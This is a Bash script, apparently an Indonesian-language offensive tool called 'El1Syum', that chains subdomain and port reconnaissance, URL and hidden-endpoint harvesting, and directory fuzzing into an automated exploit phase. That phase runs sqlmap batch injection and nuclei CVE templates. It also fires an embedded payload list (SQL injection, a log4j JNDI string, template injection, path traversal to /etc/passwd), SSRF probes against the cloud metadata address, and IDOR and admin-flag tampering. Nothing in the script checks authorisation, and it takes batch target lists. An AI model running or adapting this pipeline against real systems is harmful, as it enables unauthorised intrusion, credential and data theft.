#!/usr/bin/env bash
# =============================================================================
#  E L 1 S Y U M   |   DEEP RECON + ENDPOINT MINING + EXPLOIT PIPELINE
#  one file, one command, evidence-first
# =============================================================================
set -uo pipefail
IFS=$'\n\t'
VERSION="1.0.0"

# ---------- warna ----------
R='\033[1;31m'; G='\033[1;32m'; Y='\033[1;33m'; B='\033[1;34m'; C='\033[1;36m'; M='\033[1;35m'; D='\033[0;90m'; X='\033[0m'; BD='\033[1m'

banner(){
cat <<'EOF'

   ███████╗██╗     ██╗    ███████╗██╗   ██╗███╗   ███╗██╗██╗   ██╗
   ██╔════╝██║     ██║    ██╔════╝██║   ██║████╗ ████║██║██║   ██║
   █████╗  ██║     ██║    ███████╗██║   ██║██╔████╔██║██║██║   ██║
   ██╔══╝  ██║     ██║    ╚════██║██║   ██║██║╚██╔╝██║██║██║   ██║
   ███████╗███████╗███████╗███████║╚██████╔╝██║ ╚═╝ ██║██║╚██████╔╝
   ╚══════╝╚══════╝╚══════╝╚══════╝ ╚═════╝ ╚═╝     ╚═╝╚═╝ ╚═════╝
        D E E P   R E C O N   →   E X P L O I T   P I P E L I N E
EOF
printf "  %boperator: El1Syum  |  evidence-first  |  single-command offensive recon%b\n\n" "$C" "$X"
}

usage(){
printf '%b\n' "$(cat <<'EOF'
\033[1mPEMAKAIAN:\033[0m
  \033[1;32m./el1syum.sh target.com\033[0m                  # full pipeline (recon → exploit → report)
  \033[1;32m./el1syum.sh https://target.com/path\033[0m      # mulai dari URL
  \033[1;32m./el1syum.sh target.com --recon-only\033[0m      # tanpa exploit
  \033[1;32m./el1syum.sh target.com --fast\033[0m            # agresif (rate 120)
  \033[1;32m./el1syum.sh -f targets.txt\033[0m               # banyak target, loop

\033[1mOPSI:\033[0m
  -f FILE          daftar target (1 baris = 1 domain/URL)
  --recon-only     hentikan sebelum fase exploit
  --exploit-only   pakai hasil evidence yang sudah ada
  --no-nuclei      skip nuclei
  --no-dir         skip directory/parameter fuzz
  --no-port        skip port scan (cepat / target lokal)
  --no-passive     skip crt.sh/certspotter/otx (cepat / offline)
  --no-wayback     skip Wayback CDX (cepat / offline)
  --threads N      default 40
  --rate N         req/detik (default 25, --fast = 120)
  --wl FILE        wordlist kustom untuk ffuf
  --out DIR        default evidence-<target>
  -v, --version    tampilkan versi
  -h, --help       bantuan
EOF
)"
}

# ---------- arg parsing ----------
TARGET=""; FILE_LIST=""; RECON_ONLY=0; EXPLOIT_ONLY=0; NO_NUCLEI=0; NO_DIR=0
NO_PORT=0; NO_PASSIVE=0; NO_WAYBACK=0
FAST=0; THREADS=40; RATE=25; WL=""; OUT=""; SEED_URL=""
while [[ $# -gt 0 ]]; do
  case "$1" in
    -f) FILE_LIST="$2"; shift 2;;
    --recon-only) RECON_ONLY=1; shift;;
    --exploit-only) EXPLOIT_ONLY=1; shift;;
    --no-nuclei) NO_NUCLEI=1; shift;;
    --no-dir) NO_DIR=1; shift;;
    --no-port) NO_PORT=1; shift;;
    --no-passive) NO_PASSIVE=1; shift;;
    --no-wayback) NO_WAYBACK=1; shift;;
    --fast) FAST=1; THREADS=100; RATE=120; shift;;
    --threads) THREADS="$2"; shift 2;;
    --rate) RATE="$2"; shift 2;;
    --wl) WL="$2"; shift 2;;
    --out) OUT="$2"; shift 2;;
    -v|--version) echo "el1syum $VERSION"; exit 0;;
    -h|--help) banner; usage; exit 0;;
    -*) printf "%s[!] opsi unknown: %s%s\n" "$R" "$1" "$X"; usage; exit 1;;
    *) TARGET="$1"; shift;;
  esac
done

banner

if [[ -z "$TARGET" && -z "$FILE_LIST" ]]; then usage; exit 1; fi
[[ -n "$TARGET" ]] && ROOT_DOMAIN="$(echo "$TARGET" | sed -E 's#^[a-zA-Z][a-zA-Z0-9+.-]*://##; s#[/:?#].*$##')"
[[ -n "$FILE_LIST" ]] && ROOT_DOMAIN="batch"

OUT="${OUT:-evidence-${ROOT_DOMAIN}}"
mkdir -p "$OUT"/{recon,enum,exploit,report,exploit/payloads}

log(){ printf "%b[%s]%b %s\n" "$C" "$(date +%H:%M:%S)" "$X" "$*"; }
ok(){  printf "%b[+]%b %s\n" "$G" "$X" "$*"; }
warn(){ printf "%b[!]%b %s\n" "$Y" "$X" "$*"; }
bad(){  printf "%b[-]%b %s\n" "$R" "$X" "$*"; }
sec(){  printf "\n%b██ %s%b\n" "$M" "$*" "$X"; }
cnt(){  [[ -f "$1" ]] && wc -l < "$1" || echo 0; }

# ---------- cek tools (semua opsional, yang ada dipakai) ----------
TOOLS=(curl subfinder amass assetfinder findomain httpx naabu dnsx katana gau waybackurls hakrawler gospider ffuf feroxbuster dirsearch nuclei arjun paramspider jq python3 sqlmap dalfox qsreplace massdns)
sec "CHECK TOOLCHAIN"
HAVE=0; MISS=0
for t in "${TOOLS[@]}"; do
  if command -v "$t" >/dev/null 2>&1; then printf "  %b✓%b %s\n" "$G" "$X" "$t"; HAVE=$((HAVE+1));
  else printf "  %b·%b %s %b(missing — fallback curl/python)%b\n" "$D" "$X" "$t" "$D" "$X"; MISS=$((MISS+1)); fi
done
log "tool aktif=$HAVE missing=$MISS → fallback otomatis aktif"
[[ $FAST -eq 1 ]] && warn "mode FAST: rate=$RATE, threads=$THREADS"

# =============================================================================
# HELPER
# =============================================================================
fetch(){ # curl wrapper: url, outfile
  local u="$1" o="$2"
  curl -sSL --max-time 20 --retry 2 --retry-delay 1 -A "Mozilla/5.0 (compatible; El1SyumRecon/1.0)" "$u" -o "$o" 2>/dev/null || : > "$o"
}
ua(){ echo "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Safari/537.36 El1Syum"; }
sleep_throttle(){ [[ $FAST -eq 0 ]] && sleep "${1:-1}" || true; }
dedupe(){ [[ -s "$1" ]] && sort -u "$1" -o "$1" || : > "$1"; }

# =============================================================================
# 1. PASSIVE ENUM — subdomain (tools + curl CT/log sources)
# =============================================================================
passive_enum(){
  sec "1 PASSIVE ENUM (subdomain)"
  local S="$OUT/recon/subs.txt"
  : > "$S"

  if [[ $NO_PASSIVE -eq 0 ]]; then
  command -v subfinder >/dev/null && subfinder -d "$ROOT_DOMAIN" -silent -o "$OUT/recon/subfinder.txt" 2>/dev/null && cat "$OUT/recon/subfinder.txt" >> "$S"
  command -v amass >/dev/null && timeout 180 amass enum -passive -d "$ROOT_DOMAIN" -o "$OUT/recon/amass.txt" >/dev/null 2>&1 && cat "$OUT/recon/amass.txt" >> "$S"
  command -v assetfinder >/dev/null && assetfinder --subs-only "$ROOT_DOMAIN" >> "$S" 2>/dev/null
  command -v findomain >/dev/null && findomain -t "$ROOT_DOMAIN" -u "$OUT/recon/findomain.txt" >/dev/null 2>&1 && cat "$OUT/recon/findomain.txt" >> "$S"
  fi

  # crt.sh (curl)
  if [[ $NO_PASSIVE -eq 1 ]]; then
    log "crt.sh/certspotter/otx dilewati (--no-passive)"
  else
  log "crt.sh + certspotter + otx (curl)"
  fetch "https://crt.sh/?q=%25.${ROOT_DOMAIN}&output=json" "$OUT/recon/crt.json"
  python3 - "$OUT/recon/crt.json" >> "$S" 2>/dev/null <<'PY'
import json,sys
try:
    d=json.load(open(sys.argv[1]))
    for x in d:
        for n in str(x.get('name_value','')).split('\n'):
            n=n.strip().lstrip('*.')
            if n and '.' in n: print(n)
except Exception: pass
PY
  fetch "https://api.certspotter.com/v1/issuances?domain=${ROOT_DOMAIN}&include_subdomains=true&expand=dns_names" "$OUT/recon/certspotter.json"
  python3 - "$OUT/recon/certspotter.json" >> "$S" 2>/dev/null <<'PY'
import json,sys
try:
    for x in json.load(open(sys.argv[1])):
        for n in x.get('dns_names',[]):
            n=n.lstrip('*.')
            if '.' in n: print(n)
except Exception: pass
PY
  fetch "https://otx.alienvault.com/api/v1/indicators/domain/${ROOT_DOMAIN}/passive_dns" "$OUT/recon/otx.json"
  python3 - "$OUT/recon/otx.json" "$ROOT_DOMAIN" >> "$S" 2>/dev/null <<'PY'
import json,sys
try:
    for x in json.load(open(sys.argv[1])).get('passive_dns',[]):
        h=x.get('hostname','')
        if h.endswith('.'+sys.argv[2].split('/')[-1]): print(h)
except Exception: pass
PY
  fi
  # fallback DNS brute (curl-free, python resolver via /etc/hosts? gunakan dnsx bila ada)
  echo "$ROOT_DOMAIN" >> "$S"
  dedupe "$S"
  ok "$(wc -l < "$S") subdomain unik → $S"
}

# =============================================================================
# 2. RESOLVE + PROBE + TECH FINGERPRINT
# =============================================================================
resolve_probe(){
  sec "2 RESOLVE + HTTP PROBE + FINGERPRINT"
  local S="$OUT/recon/subs.txt" L="$OUT/recon/live.txt"
  : > "$L"

  if command -v dnsx >/dev/null; then dnsx -l "$S" -silent -a -resp -o "$OUT/recon/resolved.txt" 2>/dev/null || cp "$S" "$OUT/recon/resolved.txt"
  else cp "$S" "$OUT/recon/resolved.txt"; fi

  if command -v httpx >/dev/null; then
    httpx -l "$OUT/recon/resolved.txt" -silent -t "$THREADS" -rl "$RATE" -status-code -title -tech-detect -server -ip \
      -o "$OUT/recon/httpx.txt" 2>/dev/null || true
    awk '{print $1}' "$OUT/recon/httpx.txt" | grep -E '^https?://' >> "$L"
  else
    # fallback curl probe
    while read -r h; do
      [[ -z "$h" ]] && continue
      for p in https http; do
        code=$(curl -sS -o /dev/null -w '%{http_code}' -m 6 -A "$(ua)" "$p://$h" 2>/dev/null || true)
        [[ "$code" =~ ^[2-5][0-9][0-9]$ ]] && echo "$p://$h  [$code]" >> "$L" && break
      done
    done < "$OUT/recon/resolved.txt"
  fi
  dedupe "$L"
  ok "$(wc -l < "$L") host live → $L"
  # seed URL eksplisit
  [[ -n "$SEED_URL" ]] && echo "$SEED_URL" >> "$L" && dedupe "$L"
}

# =============================================================================
# 3. PORT SCAN (naabu + fallback curl pada port umum)
# =============================================================================
port_scan(){
  sec "3 PORT SCAN"
  local H="$OUT/recon/live.txt" P="$OUT/recon/ports.txt"; : > "$P"
  if [[ $NO_PORT -eq 1 ]]; then warn "port scan dilewati (--no-port)"; return 0; fi
  awk '{print $1}' "$H" | sed -E 's#^[a-z]+://##; s#[/:].*$##' | sort -u > "$OUT/recon/hosts.txt"
  if command -v naabu >/dev/null; then
    awk '{print $1}' "$H" | sed -E 's#^[a-z]+://##; s#[/:].*$##' | sort -u > "$OUT/recon/hosts.txt"
    naabu -l "$OUT/recon/hosts.txt" -silent -c "$THREADS" -rate "$RATE" -top-ports 1000 -o "$OUT/recon/naabu.txt" 2>/dev/null || true
    [[ -f "$OUT/recon/naabu.txt" ]] && cat "$OUT/recon/naabu.txt" >> "$P"
  else
    warn "naabu missing → fallback probe 12 port umum via curl"
    while read -r h; do
      for port in 21 22 80 443 445 8080 8081 8443 8888 9000 9200 3306; do
        code=$(curl -sS -o /dev/null -w '%{http_code}' -m 3 "http://$h:$port/" 2>/dev/null || true)
        [[ "$code" != "000" ]] && echo "$h:$port $code" >> "$P"
      done
    done < "$OUT/recon/hosts.txt"
  fi
  dedupe "$P"; ok "$(wc -l < "$P") port → $P"
}

# =============================================================================
# 4. URL HARVEST — hidden endpoint (arsip + crawler + JS)
# =============================================================================
url_harvest(){
  sec "4 URL HARVEST / HIDDEN ENDPOINT MINING"
  local U="$OUT/enum/urls.txt"; : > "$U"
  # seed URL ikut masuk daftar URL supaya target lokal / URL eksplisit tetap ter-enum
  [[ -n "$SEED_URL" ]] && echo "$SEED_URL" >> "$U"

  # arsip via curl (tanpa tools)
  if [[ $NO_WAYBACK -eq 1 ]]; then
    log "wayback CDX dilewati (--no-wayback)"
  else
  log "wayback CDX (curl)"
  for host in $(awk '{print $1}' "$OUT/recon/live.txt" | sed -E 's#^[a-z]+://##; s#[/:].*$##' | sort -u); do
    fetch "http://web.archive.org/cdx/search/cdx?url=${host}/*&output=txt&fl=original&collapse=urlkey&filter=statuscode:200&limit=8000" "$OUT/enum/wb_${host}.txt"
    [[ -f "$OUT/enum/wb_${host}.txt" ]] && cat "$OUT/enum/wb_${host}.txt" >> "$U"
    sleep_throttle 0.3
  done
  fi

  [[ $NO_WAYBACK -eq 0 ]] && command -v gau >/dev/null && gau "$ROOT_DOMAIN" -o "$OUT/enum/gau.txt" >/dev/null 2>&1 && cat "$OUT/enum/gau.txt" >> "$U"
  [[ $NO_WAYBACK -eq 0 ]] && command -v waybackurls >/dev/null && cat "$OUT/recon/subs.txt" | waybackurls >> "$U" 2>/dev/null
  command -v katana >/dev/null && katana -list "$OUT/recon/live.txt" -silent -jc -kf all -d 4 -rl "$RATE" -o "$OUT/enum/katana.txt" 2>/dev/null && cat "$OUT/enum/katana.txt" >> "$U"
  command -v hakrawler >/dev/null && hakrawler -url "$(head -1 "$OUT/recon/live.txt" | awk '{print $1}')" -d 4 >> "$U" 2>/dev/null
  command -v gospider >/dev/null && gospider -S "$OUT/recon/live.txt" -d 3 -t "$THREADS" -o "$OUT/enum/gospider" >/dev/null 2>&1 && cat "$OUT/enum/gospider"/* 2>/dev/null >> "$U"

  dedupe "$U"
  # ekstrak URL dari JS
  log "ekstrak endpoint dari file JS"
  grep -Ei '\.js($|\?)' "$U" | head -200 > "$OUT/enum/jsurls.txt" || true
  : > "$OUT/enum/js_endpoints.txt"
  while read -r ju; do
    fetch "$ju" "$OUT/enum/_js.tmp"
    grep -oE '"/[A-Za-z0-9_./?=&%-]{3,}"' "$OUT/enum/_js.tmp" 2>/dev/null \
      | tr -d '"' >> "$OUT/enum/js_endpoints.txt" || true
    sleep_throttle 0.2
  done < "$OUT/enum/jsurls.txt"
  rm -f "$OUT/enum/_js.tmp"
  dedupe "$OUT/enum/js_endpoints.txt"
  python3 - "$OUT/enum/js_endpoints.txt" "$U" >> "$U" <<'PY'
import sys
base=open(sys.argv[2]).read().splitlines()
host=next((x.split('//')[-1].split('/')[0] for x in base if '://' in x),'')
with open(sys.argv[1]) as f:
    for l in f:
        l=l.strip()
        if l.startswith('/') and host: print('https://'+host+l)
PY
  ok "$(wc -l < "$U") URL unik, $(wc -l < "$OUT/enum/js_endpoints.txt") endpoint dari JS"
}

# =============================================================================
# 5. PARAMETER + DIRECTORY FUZZ (hidden endpoint / param)
# =============================================================================
fuzz_endpoints(){
  [[ $NO_DIR -eq 1 ]] && { warn "skip fuzz (--no-dir)"; return; }
  sec "5 DIRECTORY + PARAMETER FUZZ"
  local WLFILE="${WL:-}"
  if [[ -z "$WLFILE" ]]; then
    WLFILE="$OUT/enum/wordlist.txt"
    cat > "$WLFILE" <<'EOF'
api
api/v1
api/v2
admin
administrator
internal
dev
test
staging
backup
old
private
hidden
debug
config
swagger
swagger-ui.html
openapi.json
api-docs
graphql
graphiql
actuator
actuator/env
actuator/heapdump
.env
.git/config
.git/HEAD
wp-json/wp/v2/users
.phpinfo
server-status
phpmyadmin
console
metrics
health
swagger.json
EOF
  fi
  # endpoint kandidat dari URL harvest
  grep -oE '\?[^# ]+' "$OUT/enum/urls.txt" 2>/dev/null | tr '&' '\n' | sed 's/^?//; s/=.*//' | sort -u > "$OUT/enum/params.txt" || true
  command -v paramspider >/dev/null && paramspider -d "$ROOT_DOMAIN" -o "$OUT/enum/paramspider" >/dev/null 2>&1 && cat "$OUT/enum/paramspider"/* >> "$OUT/enum/params.txt" 2>/dev/null || true
  dedupe "$OUT/enum/params.txt"
  ok "$(wc -l < "$OUT/enum/params.txt") parameter terlihat → $OUT/enum/params.txt"

  if command -v ffuf >/dev/null; then
    log "ffuf directory brute"
    local BASE; BASE="$(head -1 "$OUT/recon/live.txt" | awk '{print $1}')"
    ffuf -u "${BASE%/}/FUZZ" -w "$WLFILE" -silent -rate "$RATE" -mc all -fc 404,403 \
      -o "$OUT/enum/ffuf.json" -of json >/dev/null 2>&1 || true
    [[ -f "$OUT/enum/ffuf.json" ]] && python3 - "$OUT/enum/ffuf.json" >> "$OUT/enum/ffuf_hits.txt" 2>/dev/null <<'PY'
import json,sys
try:
    for r in json.load(open(sys.argv[1])).get('results',[]):
        print(r.get('url',''),r.get('status',''),r.get('content-length',''))
except Exception: pass
PY
  fi
  if command -v feroxbuster >/dev/null; then
    feroxbuster -u "$(head -1 "$OUT/recon/live.txt" | awk '{print $1}')" -w "$WLFILE" -s -t "$THREADS" --rate "$RATE" -o "$OUT/enum/ferox.txt" >/dev/null 2>&1 || true
  fi
  command -v arjun >/dev/null && arjun -u "$(head -1 "$OUT/enum/urls.txt")" -o "$OUT/enum/arjun.json" >/dev/null 2>&1 || true
  ok "fuzz selesai → $OUT/enum/ffuf_hits.txt"
}

# =============================================================================
# 6. NUCLEI — detection + CVE
# =============================================================================
nuclei_scan(){
  [[ $NO_NUCLEI -eq 1 ]] && { warn "skip nuclei (--no-nuclei)"; return; }
  sec "6 NUCLEI SCAN"
  command -v nuclei >/dev/null || { warn "nuclei missing"; return; }
  nuclei -l "$OUT/recon/live.txt" -silent -rate "$RATE" -c "$THREADS" \
    -severity low,medium,high,critical -o "$OUT/enum/nuclei.txt" >/dev/null 2>&1 || true
  ok "$(cnt "$OUT/enum/nuclei.txt") nuclei finding → $OUT/enum/nuclei.txt"
}

# =============================================================================
# 7. EXPLOIT — validasi differential + candidate chain
# =============================================================================
exploit_phase(){
  [[ $RECON_ONLY -eq 1 ]] && { warn "recon-only, exploit dilewati"; return; }
  sec "7 EXPLOIT / VALIDATION"
  local U="$OUT/enum/urls.txt" X="$OUT/exploit"
  mkdir -p "$X"/{sqlmap,idor,param,ssrf,jwt,nuclei_exploit,payloads}

  # 7.1 siapkan URL dengan parameter
  grep -E '\?' "$U" 2>/dev/null | head -300 > "$X/param_urls.txt" || true
  ok "$(wc -l < "$X/param_urls.txt") URL berparameter → sqlmap/validator"

  # 7.2 sqlmap batch (differential: true vs false vs error)
  if command -v sqlmap >/dev/null && [[ -s "$X/param_urls.txt" ]]; then
    log "sqlmap batch (level 3 risk 2, batch)"
    head -60 "$X/param_urls.txt" > "$X/sqlmap_targets.txt"
    sqlmap -m "$X/sqlmap_targets.txt" --batch --level 3 --risk 2 --threads 5 \
      --output-dir="$X/sqlmap" --flush-session > "$X/sqlmap_run.log" 2>&1 || true
    ok "sqlmap log → $X/sqlmap_run.log"
  else warn "sqlmap missing / tanpa URL berparameter"; fi

  # 7.3 nuclei exploit templates
  if command -v nuclei >/dev/null; then
    log "nuclei exploit + CVE templates"
    nuclei -l "$OUT/recon/live.txt" -silent -rate "$RATE" -c "$THREADS" \
      -t http/cves/,http/exposures/,http/vulnerabilities/ -o "$X/nuclei_exploit/hits.txt" >/dev/null 2>&1 || true
    ok "nuclei exploit → $X/nuclei_exploit/hits.txt"
  fi

  # 7.4 differential validator (Python murni): status/body/length baseline vs payload
  log "differential validator (IDOR / hidden param / error oracle)"
  python3 - "$X/param_urls.txt" "$X" "$RATE" <<'PY'
import sys,urllib.request,urllib.error,ssl,re,time,json,os
urls=[u.strip() for u in open(sys.argv[1]) if u.strip()][:120]
out=sys.argv[2]; rate=int(sys.argv[3]); ctx=ssl._create_unverified_context()
UA="Mozilla/5.0 El1SyumValidator/1.0"
PAYLOADS={
 "sqli":["'","' OR '1'='1","1' AND 1=2-- -","1;WAITFOR DELAY '0:0:3'--"],
 "error_oracle":["${jndi:ldap://127.0.0.1/a}","{{7*7}}","<%= 7*7 %>","../../etc/passwd"],
 "idor":["0","1","2","-1","999999"],
 "hidden_param":["admin=true","isAdmin=1","role=admin","debug=1"],
}
def req(u):
    try:
        r=urllib.request.Request(u,headers={"User-Agent":UA})
        with urllib.request.urlopen(r,timeout=7,context=ctx) as resp:
            b=resp.read(); return resp.status,len(b),b[:400].decode('utf8','ignore')
    except urllib.error.HTTPError as e:
        return e.code,len(e.read()),''
    except Exception as e:
        return 0,0,str(e)[:80]
findings=[]
for u in urls:
    try: base=req(u)
    except Exception: continue
    for cls,pl in PAYLOADS.items():
        for p in pl:
            sep='&' if '?' in u else '?'
            if cls=='idor':
                t=re.sub(r'(?<=[?&])(id|user|uid|account|order)=\d+',lambda m:m.group(1)+'='+p,u)
                if t==u: continue
            elif cls=='hidden_param': t=u+sep+p
            else: t=u+sep+p
            r=req(t)
            if r!=base and (r[0]!=base[0] or abs(r[1]-base[1])>30 or ('error' in r[2].lower() and 'error' not in base[2].lower())):
                findings.append({"url":t,"class":cls,"payload":p,"baseline":base[:2],"got":r[:2],"post_change_call":"replay+differential","effect":"candidate"})
            time.sleep(1.0/max(rate,1))
json.dump(findings,open(os.path.join(out,'differential.json'),'w'),indent=2)
open(os.path.join(out,'differential.txt'),'w').write('\n'.join(f['url']+' ['+f['class']+']' for f in findings))
print("[+] differential candidates:",len(findings))
PY

  # 7.5 SSRF param probe (collaborator-less, internal endpoints)
  log "SSRF internal-target probe"
  python3 - "$X/param_urls.txt" "$X/ssrf/hits.txt" <<'PY'
import sys,urllib.request,urllib.parse,ssl,re
ctx=ssl._create_unverified_context()
INTERNAL=["http://169.254.169.254/latest/meta-data/","http://127.0.0.1:80/","http://localhost:8080/","file:///etc/passwd","http://0.0.0.0/"]
hits=[]
for u in [x.strip() for x in open(sys.argv[1])][:80]:
    for i in INTERNAL:
        for q in re.findall(r'([?&])([^=&]+)=',u):
            t=re.sub(re.escape(q[1])+'=[^&]*',q[1]+'='+urllib.parse.quote(i,safe=''),u,count=1)
            try:
                r=urllib.request.Request(t,headers={"User-Agent":"El1Syum"})
                with urllib.request.urlopen(r,timeout=5,context=ctx) as z:
                    b=z.read(600).decode('utf8','ignore')
                    if any(k in b.lower() for k in ['ami-id','root:x:','instance','metadata','internal']):
                        hits.append(t+' :: '+i)
            except Exception: pass
open(sys.argv[2],'w').write('\n'.join(hits))
print("[+] SSRF candidate:",len(hits))
PY

  # 7.6 JWT di URL/header → decode & alg=none probe
  log "JWT presence check"
  grep -rhoE 'eyJ[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}' "$OUT/enum/urls.txt" 2>/dev/null | sort -u > "$X/jwt/tokens.txt" || true
  if [[ -s "$X/jwt/tokens.txt" ]]; then
    while read -r tok; do
      python3 - "$tok" >> "$X/jwt/decoded.txt" 2>/dev/null <<'PY'
import sys,base64,json
t=sys.argv[1].split('.')
for s in t[:2]:
    try: print(json.dumps(json.loads(base64.urlsafe_b64decode(s+'===')),indent=1))
    except Exception: pass
PY
    done < "$X/jwt/tokens.txt"
    ok "JWT tokens → $X/jwt/decoded.txt"
  else warn "tidak ada JWT di harvest URL"; fi

  # 7.7 dalfox XSS (bila ada)
  command -v dalfox >/dev/null && dalfox file "$X/param_urls.txt" --silence --no-color -o "$X/param/xss.txt" >/dev/null 2>&1 || true

  warn "fase exploit = kandidat tervalidasi differential; lanjut eksploit manual per temuan (lihat $X/differential.json)"
}

# =============================================================================
# 8. REPORT + COVERAGE
# =============================================================================
report(){
  sec "8 REPORT"
  local RPT="$OUT/report"
  {
    echo "# El1Syum Deep Recon — ${ROOT_DOMAIN}"
    echo "generated: $(date -u '+%Y-%m-%d %H:%M UTC')"
    echo
    echo "## Statistik"
    echo "- subdomain      : $(cnt "$OUT/recon/subs.txt")"
    echo "- host live      : $(cnt "$OUT/recon/live.txt")"
    echo "- port           : $(cnt "$OUT/recon/ports.txt")"
    echo "- URL harvest    : $(cnt "$OUT/enum/urls.txt")"
    echo "- parameter      : $(cnt "$OUT/enum/params.txt")"
    echo "- ffuf hits      : $(cnt "$OUT/enum/ffuf_hits.txt")"
    echo "- nuclei finding : $(cnt "$OUT/enum/nuclei.txt")"
    echo "- diff candidate : $(cnt "$OUT/exploit/differential.txt")"
    echo
    echo "## Closure discipline"
    echo "| temuan | status | bukti |"
    echo "|---|---|---|"
    if [[ $RECON_ONLY -eq 0 ]]; then
      echo "| differential candidate | open_proof_gap | exploit/differential.json |"
      echo "| sqlmap | confirmed bila dump ada | exploit/sqlmap/ |"
    else
      echo "| differential candidate | tidak dijalankan (--recon-only) | - |"
    fi
    if [[ $NO_NUCLEI -eq 0 ]]; then
      echo "| nuclei CVE | confirmed (perlu triage FP) | enum/nuclei.txt |"
    else
      echo "| nuclei CVE | tidak dijalankan (--no-nuclei) | - |"
    fi
    echo
    echo "## Artefak"
    find "$OUT" -type f | sort | sed 's/^/- /'
  } > "$RPT/summary.md"

  local c_passive='- [x] passive subdomain (subfinder/amass/curl CT/OTX/certspotter)'
  local c_port='- [x] port top-1000 (naabu / curl fallback)'
  local c_wayback='- [x] URL harvest (wayback CDX, gau, katana, gospider, JS extract)'
  local c_fuzz='- [x] parameter + directory fuzz (ffuf/ferox/arjun/paramspider)'
  local c_nuclei='- [x] nuclei detection + exploit templates'
  local c_exploit='- [x] exploit differential (sqli/error oracle/idor/hidden param/ssrf/jwt)'
  [[ $NO_PASSIVE -eq 1 ]] && c_passive='- [ ] passive subdomain (diskip: --no-passive)'
  [[ $NO_PORT -eq 1 ]] && c_port='- [ ] port top-1000 (diskip: --no-port)'
  [[ $NO_WAYBACK -eq 1 ]] && c_wayback='- [~] URL harvest (wayback/gau diskip; katana + JS extract aktif)'
  [[ $NO_DIR -eq 1 ]] && c_fuzz='- [ ] parameter + directory fuzz (diskip: --no-dir)'
  [[ $NO_NUCLEI -eq 1 ]] && c_nuclei='- [ ] nuclei detection (diskip: --no-nuclei)'
  [[ $RECON_ONLY -eq 1 ]] && c_exploit='- [ ] exploit differential (diskip: --recon-only)'

  cat > "$RPT/coverage.md" <<EOF
# Coverage — ${ROOT_DOMAIN}
${c_passive}
- [x] resolve + http probe (httpx / curl fallback)
${c_port}
${c_wayback}
${c_fuzz}
${c_nuclei}
${c_exploit}
- [ ] verifikasi manual & eskalasi tiap kandidat → OPEN_PROOF_GAP
EOF
  ok "laporan → $RPT/summary.md"
  ok "coverage  → $RPT/coverage.md"
}

# =============================================================================
# MAIN
# =============================================================================
run_one(){
  ROOT_DOMAIN="$1"
  if [[ "$ROOT_DOMAIN" =~ ^https?:// ]]; then
    SEED_URL="$ROOT_DOMAIN"
    ROOT_DOMAIN="$(echo "$ROOT_DOMAIN" | sed -E 's#^[a-z]+://##; s#[/:?#].*$##')"
  fi
  OUT="${OUT:-evidence-${ROOT_DOMAIN}}"
  mkdir -p "$OUT"/{recon,enum,exploit,report}
  log "TARGET = $ROOT_DOMAIN | OUT = $OUT"
  if [[ $EXPLOIT_ONLY -eq 1 ]]; then
    warn "mode exploit-only → pakai artefak di $OUT"
    [[ -s "$OUT/enum/urls.txt" ]] || bad "enum/urls.txt kosong — jalankan recon dulu"
    exploit_phase
  else
    passive_enum
    resolve_probe
    port_scan
    url_harvest
    fuzz_endpoints
    nuclei_scan
    exploit_phase
  fi
  report
  sec "SELESAI — $OUT/report/summary.md"
}

if [[ -n "$FILE_LIST" ]]; then
  [[ -f "$FILE_LIST" ]] || { bad "file tidak ada: $FILE_LIST"; exit 1; }
  while read -r t; do
    [[ -z "$t" || "$t" =~ ^# ]] && continue
    OUT=""; run_one "$t"
  done < "$FILE_LIST"
else
  run_one "$TARGET"
fi
